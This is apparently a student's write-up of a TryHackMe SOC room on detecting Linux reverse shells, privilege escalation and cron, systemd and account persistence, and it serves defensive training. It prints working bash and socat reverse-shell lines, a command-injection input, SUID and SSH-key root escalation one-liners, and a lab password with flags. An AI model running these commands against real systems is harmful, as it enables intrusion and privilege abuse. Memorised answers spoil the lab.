# TryHackMe Room: Linux Threat Detection 3

**Path:** SOC Level 1  
**Module Type:** Concept + Practical (Persistence Detection)  
**Difficulty:** Intermediate  
**Status:** Completed  

---

# Summary

This room covers **hands-on targeted attacks**: reverse shells, privilege escalation and persistence on Linux.

It covers:

- Reverse shell commands and detection
- Detecting escalation through surrounding events
- Cron and systemd persistence
- Backdoor users and SSH keys
- Why Linux is a valuable target

> A reverse shell means a **person is now at the keyboard**

---

# Rooms in This Module

| Order | Section | Primary Focus | Status |
|------|--------|--------------|--------|
| 1 | Introduction | Room goals | ✔ |
| 2 | Reverse Shells | Detection | ✔ |
| 3 | Privilege Escalation | Detection | ✔ |
| 4 | Startup Persistence | Cron and systemd | ✔ |
| 5 | Account Persistence | Users and keys | ✔ |
| 6 | Targeted Attacks and Recap | Impact | ✔ |
| 7 | Conclusion | Recap | ✔ |

---

# Key Concepts Covered

- bash, socat and Python reverse shells
- SUID, exploits and exposed credentials
- Persistence file locations
- Limits of process logging

---

# Room Notes & Task Breakdown

---

## Task 2: Reverse Shells

**Room Objective:**  
Spot a reverse shell and find its origin.

---

### Key Learning

- A reverse shell connects from victim to attacker
- bash, socat and Python can all create one
- Walk the tree to the exploited application

---

```bash
bash -i >& /dev/tcp/10.10.10.10/1337 0>&1
socat TCP:10.20.20.20:2525 EXEC:'bash',pty,stderr,setsid,sigint,sane
```

Python can do the same with a socket and `pty.spawn`. Find the command with `ausearch -i -x socat`, walk up to the parent, then list its children to see what the attacker did.

---

Outbound connections are usually allowed, and web exploits give a poor, non-interactive channel, so the attacker upgrades. Shell processes with a web application as ancestor are the strongest sign.

---

### Q1: Run 127.0.0.1 && whoami in the TryPingMe web app. What output do you see after the ping results?

`svctrypingme`

**Explanation:**  
The injected command runs as the service account.

---

### Q2: Try spawning a reverse shell to "attacker.thm". What is the flag returned in the TryPingMe response?

`THM{revshells_practitioner!}`

**Explanation:**  
Done against the lab app with an imaginary address.

---

### Q3: Which IP spawned a similar reverse shell via the TryPingMe app?

`10.14.105.255`

**Explanation:**  
Source tied to the shell in the scenario evidence.

---

### Insight

> A web service should not be spawning an interactive shell

---

### Common Struggles

- Recognising only the bash form

---

## Task 3: Privilege Escalation

**Room Objective:**  
Find how the attacker became root.

---

### Key Learning

- Detect discovery before and the user change after
- Old kernels, SUID files and leaked keys are routes
- Success shows as a change of user

---

| Discovery finding | Possible escalation |
|------------------|---------------------|
| Old kernel or distribution | Public exploit such as PwnKit |
| SUID `env` | `/bin/env /bin/bash -p` |
| Readable private key | `ssh root@127.0.0.1 -i <key>` |

There are too many methods to write a rule for each. Watch for the discovery before and compare the effective user before and after.

---

The method varies too much to signature, but the result is constant: a process tree where the effective user suddenly becomes root.

---

### Q1: Which command line was used to look for the "pass" keyword in files?

`grep -iR pass .`

**Explanation:**  
Recursive, case insensitive search for passwords.

---

### Q2: Which command line was used to escalate privileges to root?

`su root`

**Explanation:**  
No exploit needed once the password was found.

---

### Q3: Looking at the detected .env file, what was the root password?

`nGql1pQkGa`

**Explanation:**  
Lab credential stored in plain text.

---

### Insight

> Watch for the moment `uid` changes

---

### Common Struggles

- Looking only for known exploit names

---

## Task 4: Startup Persistence

**Room Objective:**  
Find persistence that survives a reboot.

---

### Key Learning

- Cron and systemd are plain files that can be watched
- Monitor cron paths and unit folders
- `crontab -e` and `systemctl enable` are signals

---

| Method | Watch |
|-------|-------|
| Cron | `/etc/crontab`, `/etc/cron.d*`, `/var/spool/cron/*` |
| systemd | `/etc/systemd/system/`, `/lib/systemd/system/` |
| Commands | `crontab -e`, `systemctl enable` or `start` |

```bash
ausearch -i -f /etc/systemd
ausearch -i -x crontab
```

---

Fake descriptions and trusted sounding names are common, so the `ExecStart` path or cron command is what to judge.

---

### Q1: What flag did you get after running the malware persisting as a service?

`THM{hidden_penguin!}`

**Explanation:**  
Found via the service file, then run in the lab.

---

### Q2: What flag did you get after running the malware persisting as a cron job?

`THM{ressurect_on_reboot!}`

**Explanation:**  
Found via the cron entry. The spelling is as the flag gives it.

---

### Insight

> Read what runs, not what it is called

---

### Common Struggles

- Checking cron but not systemd

---

## Task 5: Account Persistence

**Room Objective:**  
Find access that needs no malware.

---

### Key Learning

- Extra users and SSH keys give access without malware
- New sudo users appear in `auth.log`
- Watch `authorized_keys` for changes

---

```bash
grep -E 'useradd|usermod' /var/log/auth.log
ausearch -i -f /.ssh/authorized_keys
```

`echo` is a shell builtin, so a key added with it appears only as `bash`. Watching the **file** is more reliable than watching commands. Application level backdoors, such as a web shell in a CMS, may not appear in system logs at all.

---

Because nothing malicious is running, antivirus finds nothing. Reviewing accounts and key files is the only way.

---

### Q1: Which user was created and added to the sudo group?

`koichi`

**Explanation:**  
From the authentication log.

---

### Q2: Which file was changed to allow SSH key persistence?

`/root/.ssh/authorized_keys`

**Explanation:**  
A key here allows direct root login.

---

### Insight

> Access can persist with no malware at all

---

### Common Struggles

- Looking for a process that was never logged

---

## Task 6: Targeted Attacks and Recap

**Room Objective:**  
See why Linux matters even in Windows networks.

---

### Key Learning

- Linux is an entry point, espionage target and ransomware target
- Hypervisors make ransomware impact larger
- Linux monitoring is often missing

---

Linux often runs firewalls, web and mail servers and hypervisors. It can be the way into a corporate network, a target for espionage, or the point where ransomware hits many virtual machines at once.

---

### Q1: Does Linux ransomware exist and impact organizations worldwide? (Yea/Nay)

`Yea`

**Explanation:**  
Hypervisors are a prime target.

---

### Q2: Should you learn Linux threats even if working with Windows? (Yea/Nay)

`Yea`

**Explanation:**  
Most networks are mixed.

---

### Insight

> A password in a `.env` file turned a service account into root with one ordinary command

---

### Common Struggles

- Checking cron but not systemd
- Looking for an `echo` process that was never logged
- Expecting escalation to always involve an exploit

---

# Tools / Technologies Introduced

- auditd, ausearch
- socat
- cron, systemd

---

# Linux Persistence Cheat Sheet

| Mechanism | Check |
|----------|-------|
| Cron | Cron folders and user crontabs |
| Service | Unit files |
| User | `useradd`, `usermod` |
| SSH key | `authorized_keys` changes |

---

# Reflection

I now check several persistence places even after finding one.

> **Shell → Root → Persist**

### From a SOC / DFIR POV

- Rotate any password found in files on the host
- Remove every key and account, then verify after a reboot
- If malware returns, look at the public facing application
